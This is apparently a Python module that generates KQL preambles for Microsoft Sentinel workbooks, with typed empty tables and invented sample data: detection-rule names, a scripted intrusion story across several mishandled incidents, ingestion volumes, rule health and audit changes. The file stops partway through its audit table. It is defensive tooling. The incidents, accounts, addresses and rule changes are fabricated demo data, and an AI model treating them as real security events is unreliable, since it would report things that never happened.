"""The data layer: what each query starts with.

Live gives every table a typed, empty stand-in, so a workspace without that table answers with no
rows instead of an error. Sample replaces the tables with an invented company, in the same shape,
so a workbook can be seen full in an empty workspace. Names are under example.com and addresses
come from the ranges kept for documentation and testing."""

SCHEMA = {
    "SecurityIncident": "TimeGenerated:datetime, IncidentName:string, IncidentNumber:int, Title:string, Description:string, Severity:string, Status:string, Classification:string, ClassificationReason:string, ClassificationComment:string, Owner:dynamic, ProviderName:string, FirstModifiedTime:datetime, LastModifiedTime:datetime, CreatedTime:datetime, ClosedTime:datetime, RelatedAnalyticRuleIds:dynamic, AlertIds:dynamic, Comments:dynamic, Labels:dynamic, IncidentUrl:string, AdditionalData:dynamic, ModifiedBy:string",
    "SecurityAlert": "TimeGenerated:datetime, StartTime:datetime, SystemAlertId:string, AlertName:string, DisplayName:string, AlertSeverity:string, Description:string, ProductName:string, ProviderName:string, Tactics:string, Techniques:string, Entities:string, ExtendedProperties:string, Status:string",
    "SentinelHealth": "TimeGenerated:datetime, OperationName:string, SentinelResourceId:string, SentinelResourceName:string, Status:string, Description:string, Reason:string, SentinelResourceType:string, SentinelResourceKind:string, ExtendedProperties:dynamic",
    "SentinelAudit": "TimeGenerated:datetime, OperationName:string, SentinelResourceId:string, SentinelResourceName:string, Status:string, Description:string, SentinelResourceType:string, SentinelResourceKind:string, ExtendedProperties:dynamic",
    "Usage": "TimeGenerated:datetime, DataType:string, Quantity:real, IsBillable:bool, Plan:string, Solution:string",
    "LAQueryLogs": "TimeGenerated:datetime, AADEmail:string, RequestClientApp:string, QueryText:string, StatsDataProcessedKB:real, ResponseCode:int",
    "SigninLogs": "TimeGenerated:datetime, UserPrincipalName:string, UserDisplayName:string, UserId:string, IPAddress:string, AppDisplayName:string, ClientAppUsed:string, ResultType:string, ResultDescription:string, Location:string, LocationDetails:dynamic, DeviceDetail:dynamic, RiskLevelDuringSignIn:string, RiskState:string, RiskEventTypes_V2:string, UserType:string, ResourceDisplayName:string, AuthenticationDetails:string, ConditionalAccessPolicies:dynamic, AuthenticationRequirement:string, ConditionalAccessStatus:string, UserAgent:string, AutonomousSystemNumber:string",
    "AADNonInteractiveUserSignInLogs": "TimeGenerated:datetime, UserPrincipalName:string, IPAddress:string, AppDisplayName:string, ClientAppUsed:string, ResultType:string, ResultDescription:string, Location:string, DeviceDetail:string, RiskLevelDuringSignIn:string, RiskState:string, RiskEventTypes_V2:string, UserType:string, ResourceDisplayName:string, AuthenticationDetails:string, ConditionalAccessPolicies:string, AuthenticationRequirement:string, ConditionalAccessStatus:string, UserAgent:string",
    "AADServicePrincipalSignInLogs": "TimeGenerated:datetime, ServicePrincipalName:string, ServicePrincipalId:string, AppId:string, ResourceDisplayName:string, ResultType:string, ResultDescription:string, IPAddress:string, Location:string, ClientCredentialType:string, ServicePrincipalCredentialKeyId:string",
    "AuditLogs": "TimeGenerated:datetime, OperationName:string, Category:string, Result:string, InitiatedBy:dynamic, TargetResources:dynamic, AdditionalDetails:dynamic, CorrelationId:string",
    "OfficeActivity": "TimeGenerated:datetime, UserId:string, Operation:string, OfficeWorkload:string, ClientIP:string, OfficeObjectId:string, SourceFileName:string, Parameters:string, ResultStatus:string",
    "AzureActivity": "TimeGenerated:datetime, Caller:string, CallerIpAddress:string, OperationNameValue:string, ActivityStatusValue:string, ActivitySubstatusValue:string, ResourceGroup:string, _ResourceId:string, CategoryValue:string, CorrelationId:string, Properties:string, Properties_d:dynamic",
    "Heartbeat": "TimeGenerated:datetime, Computer:string, OSType:string",
    "CommonSecurityLog": "TimeGenerated:datetime, DeviceVendor:string, DeviceProduct:string, DeviceName:string, Computer:string, SourceIP:string, DestinationIP:string, SourceUserName:string, DestinationHostName:string, DeviceAction:string, Activity:string, SentBytes:long, RequestURL:string",
    "ThreatIntelIndicators": "TimeGenerated:datetime, ObservableKey:string, ObservableValue:string, Confidence:int, IsActive:bool, SourceSystem:string, Data:dynamic, ValidUntil:datetime",
    "BehaviorAnalytics": "TimeGenerated:datetime, UserPrincipalName:string, ActivityType:string, ActionType:string, InvestigationPriority:int, SourceIPAddress:string",
    "IdentityInfo": "TimeGenerated:datetime, AccountUPN:string, AccountDisplayName:string, Department:string, JobTitle:string, Manager:string, AssignedRoles:dynamic, GroupMembership:dynamic, IsAccountEnabled:bool",
}

# Defender tables: only the columns the workbooks read, with the types the real tables have.
COLUMNS = {
    "DeviceInfo": "TimeGenerated DeviceId DeviceName DeviceType DeviceCategory OSPlatform OSVersionInfo ClientVersion OnboardingStatus SensorHealthState ExposureLevel IsInternetFacing PublicIP MachineGroup LoggedOnUsers",
    "DeviceProcessEvents": "TimeGenerated DeviceId DeviceName FileName FolderPath ProcessCommandLine ProcessId ProcessCreationTime AccountName AccountUpn SHA256 ProcessVersionInfoCompanyName InitiatingProcessFileName InitiatingProcessCommandLine InitiatingProcessId InitiatingProcessCreationTime InitiatingProcessParentFileName InitiatingProcessParentId",
    "DeviceNetworkEvents": "TimeGenerated DeviceId DeviceName ActionType RemoteIP RemotePort RemoteUrl RemoteIPType LocalPort Protocol InitiatingProcessFileName InitiatingProcessCommandLine InitiatingProcessId InitiatingProcessAccountName InitiatingProcessAccountUpn InitiatingProcessVersionInfoCompanyName",
    "DeviceFileEvents": "TimeGenerated DeviceId DeviceName ActionType FileName FolderPath SHA256 FileOriginUrl FileSize InitiatingProcessFileName InitiatingProcessId InitiatingProcessAccountName InitiatingProcessAccountUpn",
    "DeviceLogonEvents": "TimeGenerated DeviceId DeviceName ActionType AccountName AccountDomain LogonType IsLocalAdmin RemoteIP RemoteIPType RemoteDeviceName FailureReason Protocol",
    "DeviceEvents": "TimeGenerated DeviceId DeviceName ActionType FileName FolderPath ProcessCommandLine SHA256 RemoteUrl RemoteIP AccountName InitiatingProcessFileName InitiatingProcessFolderPath InitiatingProcessCommandLine InitiatingProcessAccountName AdditionalFields",
    "DeviceRegistryEvents": "TimeGenerated DeviceId DeviceName ActionType RegistryKey RegistryValueName RegistryValueData InitiatingProcessFileName InitiatingProcessAccountName",
    "EmailEvents": "TimeGenerated NetworkMessageId Subject SenderFromAddress SenderFromDomain SenderDisplayName SenderMailFromDomain SenderIPv4 RecipientEmailAddress RecipientDomain EmailDirection DeliveryAction DeliveryLocation LatestDeliveryLocation LatestDeliveryAction ThreatTypes ThreatNames DetectionMethods ConfidenceLevel EmailAction EmailActionPolicy OrgLevelAction OrgLevelPolicy UserLevelAction UserLevelPolicy ExchangeTransportRule Connectors AuthenticationDetails IsFirstContact UrlCount AttachmentCount EmailClusterId",
    "EmailPostDeliveryEvents": "TimeGenerated NetworkMessageId RecipientEmailAddress Action ActionType ActionTrigger ActionResult DeliveryLocation ThreatTypes",
    "EmailUrlInfo": "TimeGenerated NetworkMessageId Url UrlDomain UrlLocation",
    "EmailAttachmentInfo": "TimeGenerated NetworkMessageId RecipientEmailAddress FileName FileType SHA256 ThreatTypes ThreatNames SenderFromAddress",
    "UrlClickEvents": "TimeGenerated Url ActionType AccountUpn Workload NetworkMessageId IPAddress ThreatTypes IsClickedThrough AppName",
    "IdentityLogonEvents": "TimeGenerated ActionType Application LogonType Protocol FailureReason AccountName AccountDomain AccountUpn AccountDisplayName DeviceName DeviceType OSPlatform IPAddress DestinationDeviceName TargetDeviceName Location AdditionalFields",
    "IdentityQueryEvents": "TimeGenerated ActionType QueryType QueryTarget Query Protocol AccountName AccountUpn DeviceName IPAddress DestinationDeviceName",
    "IdentityDirectoryEvents": "TimeGenerated ActionType Application AccountName AccountUpn AccountDisplayName TargetAccountUpn TargetAccountDisplayName TargetDeviceName DeviceName IPAddress DestinationDeviceName AdditionalFields",
    "CloudAppEvents": "TimeGenerated Application ActionType ActivityType AccountId AccountType AccountDisplayName AccountObjectId IPAddress City CountryCode ISP UserAgent IsAdminOperation IsAnonymousProxy IsExternalUser ObjectName ObjectType OAuthAppId UncommonForUser LastSeenForUser RawEventData ActivityObjects",
    "AlertInfo": "TimeGenerated AlertId Title Category Severity ServiceSource DetectionSource AttackTechniques",
    "AlertEvidence": "TimeGenerated AlertId EntityType EvidenceRole AccountName AccountUpn DeviceId DeviceName FileName SHA256 RemoteIP RemoteUrl NetworkMessageId",
}


def _typed():
    import json
    import pathlib

    real = json.loads((pathlib.Path(__file__).parent / "tables.json").read_text())
    for t, cols in COLUMNS.items():
        SCHEMA[t] = ", ".join(f"{c}:{real[t][c]}" for c in cols.split())


_typed()


def live(tables, extra=""):
    out = ["let IsSample = false;", "let T0 = now();"]
    for t in tables:
        out.append(f"let {t} = union isfuzzy=true (datatable({SCHEMA[t]})[]), ({t});")
    if extra:
        out.append(extra.strip())
    return "\n".join(out) + "\n"


def sample(*fragments):
    return "\n".join(["let IsSample = true;", "let T0 = bin(now(), 15m);", *[f.strip() for f in fragments]]) + "\n"


RULES = """
let SampleRules = datatable(Lo:int, Hi:int, Detection:string, Level:string, Tactic:string, Technique:string, Product:string, Tp:int, Bp:int, Fp:int, Minutes:int, NoisyAccount:string, NoisyHost:string, NoisyIp:string, Share:int, Kinds:string)[
    0, 240, "Rare process on a server", "Low", "Execution", "T1059", "Azure Sentinel", 0, 80, 18, 12, "svc-backup", "BKP-01", "", 84, "account,host",
    240, 420, "Impossible travel", "Medium", "InitialAccess", "T1078", "Azure Sentinel", 2, 34, 60, 21, "liam.walsh", "", "192.0.2.44", 62, "account,ip",
    420, 540, "Brute force against RDP", "Low", "CredentialAccess", "T1110", "Azure Sentinel", 1, 72, 25, 9, "svc-scan", "SCAN-01", "10.20.0.50", 90, "account,host,ip",
    540, 620, "Password spray against many accounts", "Medium", "CredentialAccess", "T1110.003", "Azure Sentinel", 20, 22, 42, 31, "", "", "", 0, "account,ip",
    620, 710, "Sign-in from a country new to the user", "Medium", "InitialAccess", "T1078.004", "Azure Sentinel", 11, 62, 21, 25, "", "", "", 0, "account,ip",
    710, 750, "Inbox rule hides or forwards mail", "Medium", "Collection", "T1114.003", "Azure Sentinel", 42, 42, 10, 38, "", "", "", 0, "account",
    750, 820, "Mass download from SharePoint", "Medium", "Exfiltration", "T1567", "Azure Sentinel", 9, 76, 12, 33, "omar.haddad", "", "", 44, "account,ip",
    820, 865, "Connection to a known bad address", "High", "CommandAndControl", "T1071", "Azure Sentinel", 28, 10, 58, 41, "", "", "198.51.100.80", 35, "host,ip",
    865, 895, "Privileged role assigned outside PIM", "High", "PrivilegeEscalation", "T1098", "Azure Sentinel", 13, 82, 3, 27, "tom.reyes", "", "", 55, "account",
    895, 920, "MFA method added after a risky sign-in", "Medium", "Persistence", "T1556.006", "Azure Sentinel", 48, 42, 6, 45, "", "", "", 0, "account,ip",
    920, 980, "Malware blocked on a device", "Medium", "Execution", "T1204.002", "Microsoft Defender for Endpoint", 64, 18, 15, 18, "", "", "", 0, "account,host",
    980, 1000, "New local administrator on a device", "Medium", "PrivilegeEscalation", "T1136.001", "Azure Sentinel", 10, 84, 4, 16, "", "", "", 0, "account,host"
];
"""

NAMES = """
let SampleFirst = dynamic(["aisha","ben","carla","dario","emma","felix","grace","hugo","iris","jack","kira","leon","mina","nils","olga","pavel","rosa","sami","tara","yuri"]);
let SampleLast = dynamic(["adams","baker","castro","dubois","evans","fischer","gupta","hansen","ito","jensen","kovacs","larsen","moreau","nunez","okafor","patel","quinn","rivera","singh","turner"]);
let SampleAnalysts = dynamic(["amelia.stone","jonas.berg","noor.malik","diego.luna"]);
let SamplePerson = (N:long) { strcat(SampleFirst[toint(N % 20)], ".", SampleLast[toint((N * 7 + N / 20) % 20)]) };
"""

INCIDENTS = (
    RULES
    + NAMES
    + """
// One attack in seven incidents, each closed or missed on its own, and a smaller one that was handled.
let SampleStory = datatable(Hours:real, Detection:string, Level:string, Tactic:string, Technique:string, Product:string, State:string, Verdict:string, Why:string, Note:string, Who:string, E:dynamic)[
    201.3, "Password spray against many accounts", "Medium", "CredentialAccess", "T1110.003", "Azure Sentinel", "Closed", "Undetermined", "", "Stopped by itself, no success seen in the first hour.", "noor.malik", dynamic(["account:maya.chen","account:tom.reyes","account:hana.sato","ip:203.0.113.77"]),
    178.2, "Sign-in from a country new to the user", "Medium", "InitialAccess", "T1078.004", "Azure Sentinel", "Closed", "BenignPositive", "SuspiciousButExpected", "User travels often.", "jonas.berg", dynamic(["account:maya.chen","ip:203.0.113.77"]),
    177.6, "MFA method added after a risky sign-in", "Medium", "Persistence", "T1556.006", "Azure Sentinel", "Closed", "FalsePositive", "InaccurateData", "The help desk resets methods every day.", "amelia.stone", dynamic(["account:maya.chen","ip:203.0.113.77"]),
    130.4, "Inbox rule hides or forwards mail", "Medium", "Collection", "T1114.003", "Azure Sentinel", "Closed", "BenignPositive", "SuspiciousButExpected", "Looks like a newsletter rule.", "diego.luna", dynamic(["account:maya.chen","mailbox:maya.chen@example.com"]),
    46.8, "Mass download from SharePoint", "Medium", "Exfiltration", "T1567", "Azure Sentinel", "New", "", "", "", "", dynamic(["account:maya.chen","ip:203.0.113.77","file:Payroll-2026.xlsx"]),
    20.9, "Rare process on a server", "Low", "Execution", "T1059", "Azure Sentinel", "Closed", "BenignPositive", "SuspiciousButExpected", "Usual backup noise.", "jonas.berg", dynamic(["account:maya.chen","host:FIN-SQL-02"]),
    4.6, "Connection to a known bad address", "High", "CommandAndControl", "T1071", "Azure Sentinel", "New", "", "", "", "", dynamic(["host:FIN-SQL-02","ip:198.51.100.23"]),
    62.1, "Phishing link opened", "Medium", "InitialAccess", "T1566.002", "Microsoft Defender for Office 365", "Closed", "TruePositive", "SuspiciousActivity", "Link blocked for everyone, password reset.", "amelia.stone", dynamic(["account:priya.nair","host:HR-LT-203","url:https://login.example.net/verify"]),
    61.8, "Malware blocked on a device", "Medium", "Execution", "T1204.002", "Microsoft Defender for Endpoint", "Closed", "TruePositive", "SuspiciousActivity", "Cleaned and scanned.", "amelia.stone", dynamic(["account:priya.nair","host:HR-LT-203"]),
    2.2, "Privileged role assigned outside PIM", "High", "PrivilegeEscalation", "T1098", "Azure Sentinel", "Active", "", "", "Asked the owner to confirm the change.", "amelia.stone", dynamic(["account:tom.reyes"])
];
let SampleUsual = materialize(
    range N from 1 to 1500 step 1
    | extend Pick = toint(hash(strcat("rule", N), 1000)), Day = toint(hash(strcat("day", N), 91)), H = toint(hash(strcat("hour", N), 100)), V = toint(hash(strcat("verdict", N), 100)), S = toint(hash(strcat("state", N), 100)), J = toint(hash(strcat("minute", N), 60)), X = toint(hash(strcat("entity", N), 100)), Key = 1
    | join kind=inner (SampleRules | extend Key = 1) on Key
    | where Pick >= Lo and Pick < Hi
    | extend Hour = case(Detection == "Rare process on a server" and H < 70, 2, H < 72, 8 + H % 10, H % 24)
    | extend Created = startofday(T0) - Day * 1d + Hour * 1h + J * 1m
    | where Created < T0 and not(dayofweek(Created) in (0d, 6d) and X % 5 > 1)
    | extend Wait = case(Hour between (8 .. 17), 6.0 + J % 40, Hour between (18 .. 22), 40.0 + J * 2, 140.0 + J * 5) * case(Level == "High", 0.4, Level == "Medium", 1.0, 2.2)
    | extend Touched = Created + Wait * 1m
    | extend Closed = Touched + Minutes * (0.5 + J / 40.0) * 1m + iff(S < 4, 12d, 0d)
    | extend State = case(Touched > T0, "New", Closed > T0, "Active", "Closed")
    | extend Verdict = case(State != "Closed", "", V < Tp, "TruePositive", V < Tp + Bp, "BenignPositive", V < Tp + Bp + Fp, "FalsePositive", "Undetermined")
    | extend Why = case(Verdict == "TruePositive", "SuspiciousActivity", Verdict == "BenignPositive", "SuspiciousButExpected", Verdict == "FalsePositive", iff(V % 3 == 0, "InaccurateData", "IncorrectAlertLogic"), "")
    | extend Who = iff(State == "New", "", tostring(SampleAnalysts[toint(hash(strcat("analyst", N), 4))]))
    | extend Note = case(State != "Closed" or V % 4 == 0, "", Verdict == "FalsePositive", "Not what the rule is looking for.", Verdict == "BenignPositive", "Known activity.", Verdict == "TruePositive", "Contained.", "")
    | extend Account = iff(X < Share and isnotempty(NoisyAccount), NoisyAccount, SamplePerson(hash(strcat("who", N), 120)))
    | extend Host = iff(X < Share and isnotempty(NoisyHost), NoisyHost, iff(N % 3 == 0, strcat("SRV-", 100 + N % 40), strcat("LT-", 1000 + hash(strcat("who", N), 120))))
    | extend Ip = iff(X < Share and isnotempty(NoisyIp), NoisyIp, strcat("198.18.", hash(strcat("a", N), 250), ".", hash(strcat("b", N), 250)))
    | extend E = array_concat(iff(Kinds has "account", pack_array(strcat("account:", Account)), dynamic([])), iff(Kinds has "host", pack_array(strcat("host:", Host)), dynamic([])), iff(Kinds has "ip", pack_array(strcat("ip:", Ip)), dynamic([])))
    | project Id = strcat("sample-", N), Created, Touched, Closed, Detection, Level, Tactic, Technique, Product, State, Verdict, Why, Note, Who, E);
// Two rules for the same thing: most new local administrators are also reported by the endpoint product.
let SampleTwins = SampleUsual
    | where Detection == "New local administrator on a device" and State == "Closed" and hash(strcat("twin", Id), 10) < 8
    | extend Late = 1m * (3 + hash(strcat("late", Id), 70))
    | where Closed + Late < T0
    | extend Id = strcat(Id, "-twin"), Created = Created + Late, Touched = Touched + Late, Closed = Closed + Late, Detection = "Local administrator added from the command line", Product = "Microsoft Defender for Endpoint"
    | project-away Late;
let SampleIncidents = materialize(SampleUsual
    | union SampleTwins, (SampleStory
        | extend Id = strcat("story-", toint(Hours * 10)), Created = T0 - Hours * 1h
        | extend Touched = Created + 38m, Closed = Created + 71m
        | project Id, Created, Touched, Closed, Detection, Level, Tactic, Technique, Product, State, Verdict, Why, Note, Who, E)
    | sort by Created asc
    | extend Number = toint(4000 + row_number()));
let SecurityIncident = SampleIncidents
    | extend LastModifiedTime = case(State == "Closed", Closed, State == "Active", Touched, Created)
    | project TimeGenerated = LastModifiedTime, IncidentName = Id, IncidentNumber = Number, Title = Detection, Description = "", Severity = Level, Status = State, Classification = Verdict, ClassificationReason = Why, ClassificationComment = iff(State == "Closed", Note, ""), Owner = iff(isempty(Who), dynamic({"assignedTo": null, "userPrincipalName": null}), bag_pack("assignedTo", Who, "userPrincipalName", strcat(Who, "@example.com"))), ProviderName = "Azure Sentinel", FirstModifiedTime = iff(State == "New", datetime(null), Touched), LastModifiedTime, CreatedTime = Created, ClosedTime = iff(State == "Closed", Closed, datetime(null)), RelatedAnalyticRuleIds = pack_array(Detection), AlertIds = pack_array(strcat("alert-", Id)), Comments = iff(State == "Active" and isnotempty(Note), pack_array(bag_pack("message", Note, "author", bag_pack("name", Who), "createdTimeUtc", Touched)), dynamic([])), Labels = dynamic([]), IncidentUrl = "", AdditionalData = bag_pack("tactics", pack_array(Tactic), "techniques", pack_array(Technique), "alertsCount", 1, "alertProductNames", pack_array(Product)), ModifiedBy = iff(isempty(Who), "Incident created from alert", strcat(Who, "@example.com"));
let SecurityAlert = SampleIncidents
    | mv-expand Item = E to typeof(string)
    | extend Kind = tostring(split(Item, ":")[0]), Value = substring(Item, indexof(Item, ":") + 1)
    | extend Entity = case(
        Kind == "account", bag_pack("Type", "account", "Name", Value, "UPNSuffix", "example.com"),
        Kind == "ip", bag_pack("Type", "ip", "Address", Value),
        Kind == "host", bag_pack("Type", "host", "HostName", Value),
        Kind == "mailbox", bag_pack("Type", "mailbox", "MailboxPrimaryAddress", Value),
        Kind == "url", bag_pack("Type", "url", "Url", Value),
        bag_pack("Type", "file", "Name", Value))
    | summarize Entities = tostring(make_list(Entity)), arg_max(Created, Detection, Level, Tactic, Technique, Product) by Id
    | project TimeGenerated = Created + 2m, StartTime = Created - 9m, SystemAlertId = strcat("alert-", Id), AlertName = Detection, DisplayName = Detection, AlertSeverity = Level, Description = "", ProductName = Product, ProviderName = iff(Product == "Azure Sentinel", "ASI Scheduled Alerts", "MDATP"), Tactics = Tactic, Techniques = tostring(pack_array(Technique)), Entities, ExtendedProperties = tostring(bag_pack("Analytic Rule Name", Detection)), Status = "New";
"""
)

# Entities of an alert as plain rows: the same few lines wherever alerts are read by entity.
ENTITIES = """
let EntityRows = (T:(SystemAlertId:string, Entities:string)) {
    T
    | mv-expand E = parse_json(Entities)
    | extend Kind = tolower(tostring(E.Type))
    | extend Entity = tolower(case(
        Kind == "account", case(
            isnotempty(E.Name) and isnotempty(E.UPNSuffix), strcat(E.Name, "@", E.UPNSuffix),
            isnotempty(E.UserPrincipalName), tostring(E.UserPrincipalName),
            isnotempty(E.Name), tostring(E.Name),
            tostring(E.AadUserId)),
        Kind == "ip", tostring(E.Address),
        Kind == "host", tostring(E.HostName),
        Kind == "file", tostring(E.Name),
        Kind == "filehash", tostring(E.Value),
        Kind == "url", tostring(E.Url),
        Kind == "dns", tostring(E.DomainName),
        Kind == "mailbox", tostring(E.MailboxPrimaryAddress),
        Kind == "azure-resource", tostring(split(tostring(E.ResourceId), "/")[-1]),
        Kind == "process", tostring(E.CommandLine),
        ""))
    | where isnotempty(Entity)
    | distinct SystemAlertId, Kind, Entity
};
"""

# Hourly ingestion for five weeks: a working-day rhythm, one table growing, one that stopped four hours ago.
USAGE = """
let SampleTables = datatable(Table:string, Mb:real, Swing:real, Growth:real, Plan:string)[
    "CommonSecurityLog", 5200, 0.55, 0.0, "Analytics",
    "AADNonInteractiveUserSignInLogs", 1500, 0.6, 0.0, "Analytics",
    "SecurityEvent", 1350, 0.35, 0.0, "Analytics",
    "DeviceProcessEvents", 900, 0.5, 0.0, "Analytics",
    "AzureDiagnostics", 760, 0.2, 0.9, "Analytics",
    "DeviceNetworkEvents", 640, 0.5, 0.0, "Analytics",
    "SigninLogs", 210, 0.65, 0.0, "Analytics",
    "OfficeActivity", 160, 0.7, 0.0, "Analytics",
    "Syslog", 340, 0.15, 0.0, "Analytics",
    "AuditLogs", 48, 0.6, 0.0, "Analytics",
    "CloudAppEvents", 260, 0.6, 0.0, "Analytics",
    "ContainerLogV2", 420, 0.1, 0.0, "Basic",
    "AWSCloudTrail", 95, 0.2, 0.0, "Analytics",
    "SecurityAlert", 3, 0.3, 0.0, "Analytics",
    "SecurityIncident", 2, 0.3, 0.0, "Analytics",
    "AzureActivity", 22, 0.5, 0.0, "Analytics",
    "AADServicePrincipalSignInLogs", 130, 0.1, 0.0, "Analytics",
    "EmailEvents", 95, 0.7, 0.0, "Analytics",
    "EmailUrlInfo", 60, 0.7, 0.0, "Analytics",
    "UrlClickEvents", 7, 0.8, 0.0, "Analytics",
    "DeviceFileEvents", 410, 0.5, 0.0, "Analytics",
    "DeviceRegistryEvents", 330, 0.4, 0.0, "Analytics",
    "DeviceEvents", 390, 0.5, 0.0, "Analytics",
    "DeviceLogonEvents", 105, 0.6, 0.0, "Analytics",
    "IdentityLogonEvents", 140, 0.6, 0.0, "Analytics",
    "ThreatIntelIndicators", 18, 0.1, 0.0, "Analytics"
];
let Usage = materialize(
    range Hour from bin(T0, 1h) - 35d to bin(T0, 1h) - 1h step 1h
    | extend Key = 1
    | join kind=inner (SampleTables | extend Key = 1) on Key
    | extend OfDay = (Hour - startofday(Hour)) / 1h, Weekend = dayofweek(Hour) in (0d, 6d), Age = (T0 - Hour) / 1d
    | extend Shape = (1.0 - Swing) + Swing * exp(-pow((OfDay - 13.0) / 4.5, 2)) * iff(Weekend, 0.25, 1.0)
    | extend Quantity = Mb * Shape * (1.0 + Growth * (35.0 - Age) / 35.0) * (0.92 + hash(strcat(Table, Hour), 16) / 100.0)
    | extend Quantity = Quantity * case(Table == "IdentityLogonEvents" and Hour > T0 - 30h, 0.14, Table == "ContainerLogV2" and Hour > T0 - 26h, 3.3, 1.0)
    | where not(Table == "CommonSecurityLog" and Hour > T0 - 5h) and not(Table == "AWSCloudTrail" and Hour > T0 - 3d)
    | project TimeGenerated = Hour, DataType = Table, Quantity, IsBillable = Table != "SecurityAlert", Plan, Solution = "Security");
"""

# Runs of rules, connectors and playbooks, with two rules, one connector and one playbook in trouble.
HEALTH = """
let SentinelHealth = materialize(
    datatable(Name:string, Type:string, Kind:string, Every:timespan, Look:timespan, FailFrom:timespan, Why:string, What:string)[
        "Rare process on a server", "Analytics rule", "Scheduled", 1h, 1h, 9h, "The query uses a column that no longer exists.", "Failure",
        "Impossible travel", "Analytics rule", "Scheduled", 1h, 1h, 0h, "", "",
        "Brute force against RDP", "Analytics rule", "Scheduled", 1h, 1h, 0h, "", "",
        "Password spray against many accounts", "Analytics rule", "Scheduled", 1h, 1h, 0h, "", "",
        "Sign-in from a country new to the user", "Analytics rule", "Scheduled", 5m, 5m, 0h, "", "",
        "Inbox rule hides or forwards mail", "Analytics rule", "Scheduled", 1h, 1h, 0h, "", "",
        "Mass download from SharePoint", "Analytics rule", "Scheduled", 1h, 1h, 27h, "The query was cancelled after running for ten minutes.", "Failure",
        "Connection to a known bad address", "Analytics rule", "Scheduled", 15m, 15m, 0h, "", "",
        "Privileged role assigned outside PIM", "Analytics rule", "Scheduled", 15m, 1h, 0h, "", "",
        "MFA method added after a risky sign-in", "Analytics rule", "Scheduled", 1h, 1d, 0h, "", "",
        "New local administrator on a device", "Analytics rule", "Scheduled", 1h, 1h, 0h, "", "",
        "DNS tunnelling", "Analytics rule", "Scheduled", 1h, 1d, 0h, "", "",
        "Amazon Web Services", "Data connector", "AmazonWebServicesCloudTrail", 6h, 0h, 75h, "Access to the storage bucket was denied.", "Failure",
        "Microsoft Entra ID", "Data connector", "AzureActiveDirectory", 6h, 0h, 0h, "", "",
        "Open a ticket", "Playbook", "", 4h, 0h, 6h, "The connection to the ticket system has expired.", "Failure",
        "Add user details", "Playbook", "", 2h, 0h, 0h, "", "",
        "Assign high severity incidents", "Automation rule", "", 3h, 0h, 0h, "", "",
        "Close backup account incidents", "Automation rule", "", 8h, 0h, 0h, "", "",
        "Tag incidents on privileged accounts", "Automation rule", "", 2h, 0h, 5h, "The playbook Add user details could not be started: missing permissions.", "Failure"
    ]
    | extend Runs = range(0, toint(iff(Every < 1h, 2d, 7d) / Every) - 1)
    | mv-expand Run = Runs to typeof(long)
    | extend TimeGenerated = bin(T0, 1h) - Run * Every - 3m
    | extend Failed = FailFrom > 0h and TimeGenerated > T0 - FailFrom
    | project TimeGenerated, OperationName = case(Type == "Analytics rule", "Scheduled analytics rule run", Type == "Playbook", "Playbook was triggered", Type == "Automation rule", "Automation rule run", "Data fetch status change"), SentinelResourceId = Name, SentinelResourceName = Name, Status = iff(Failed, "Failure", "Success"), Description = iff(Failed, Why, ""), Reason = "", SentinelResourceType = Type, SentinelResourceKind = Kind, ExtendedProperties = iff(Type in ("Playbook", "Automation rule"), bag_pack("IncidentNumber", tostring(5231 - Run * 3), "TriggeredOn", "Incident"), bag_pack("QueryPeriod", tostring(Look), "QueryFrequency", tostring(Every), "RuleId", Name)));
"""

# Changes to analytics rules, with the rule before and after, the way Sentinel's audit table records them.
AUDIT = """
let SampleRuleText = (Table:string, Body:string) { strcat(Table, "\\n| where TimeGenerated > ago(1h)\\n", Body) };
let SentinelAudit = materialize(
    datatable(Hours:real, Who:string, Ip:string, Rule:string, Verb:string, Before:dynamic, After:dynamic)[
        3.1, "tom.reyes@example.com", "203.0.113.77", "Connection to a known bad address", "Write", dynamic({"enabled": true, "suppressionEnabled": false, "severity": "High"}), dynamic({"enabled": true, "suppressionEnabled": true, "severity": "High"}),
        7.4, "tom.reyes@example.com", "203.0.113.77", "Mass download from SharePoint", "Write", dynamic({"enabled": true, "severity": "Medium"}), dynamic({"enabled": false, "severity": "Medium"}),
        9.2, "noor.malik@example.com", "192.0.2.10", "Rare process on a server", "Write", dynamic({"enabled": true, "severity": "Low", "query": "DeviceProcessEvents\\n| where TimeGenerated > ago(1h)\\n| where DeviceName startswith \\"SRV-\\"\\n| summarize Runs = count() by FileName, InitiatingProcessAccountName\\n| where Runs < 3"}), dynamic({"enabled": true, "severity": "Low", "query": "DeviceProcessEvents\\n| where TimeGenerated > ago(1h)\\n| where DeviceName startswith \\"SRV-\\"\\n| where ProcessUser !in~ (\\"svc-backup\\")\\n| summarize Runs = count() by FileName, ProcessUser\\n| where Runs < 3"}),
        31.0, "amelia.stone@example.com", "192.0.2.11", "Impossible travel", "Write", dynamic({"enabled": true, "severity": "Medium", "triggerThreshold": 0}), dynamic({"enabled": true, "severity": "Medium", "triggerThreshold": 3}),
        54.0, "jonas.berg@example.com", "192.0.2.12", "Brute force against RDP", "Write", dynamic({"enabled": true, "severity": "Medium", "queryFrequency": "PT1H"}), dynamic({"enabled": true, "severity": "Low", "queryFrequency": "PT1H"}),
        76.0, "terraform-deploy", "192.0.2.30", "Password spray against many accounts", "Write", dynamic({"enabled": true, "severity": "Medium", "queryPeriod": "PT1H", "query": "SigninLogs\\n| where ResultType in (\\"50126\\", \\"50053\\")\\n| summarize Accounts = dcount(UserPrincipalName) by IPAddress\\n| where Accounts > 20"}), dynamic({"enabled": true, "severity": "Medium", "queryPeriod": "PT1H", "query": "SigninLogs\\n| where ResultType in (\\"50126\\", \\"50053\\", \\"50055\\")\\n| summarize Accounts = dcount(UserPrincipalName) by IPAddress\\n| where Accounts > 10"}),
        76.0, "terraform-deploy", "192.0.2.30", "New local administrator on a device", "Write", dynamic(null), dynamic({"enabled": true, "severity": "Medium"}),
        76.1, "terraform-deploy", "192.0.2.30", "DNS tunnelling", "Write", dynamic(null), dynamic({"enabled": true, "severity": "Medium"}),
        120.5, "diego.luna@example.com", "192.0.2.13", "Sign-in from a country new to the user", "Write", dynamic({"enabled": true, "severity": "Medium", "query": "SigninLogs\\n| where ResultType == 0\\n| join kind=leftanti Known on UserPrincipalName, Location"}), dynamic({"enabled": true, "severity": "Medium", "query": "SigninLogs\\n| where ResultType == 0\\n| where IPAddress != \\"192.0.2.44\\"\\n| join kind=leftanti Known on UserPrincipalName, Location"}),
        170.0, "terraform-deploy", "192.0.2.30", "Legacy VPN sign-in", "Delete", dynamic({"enabled": false, "severity": "Low"}), dynamic(null),
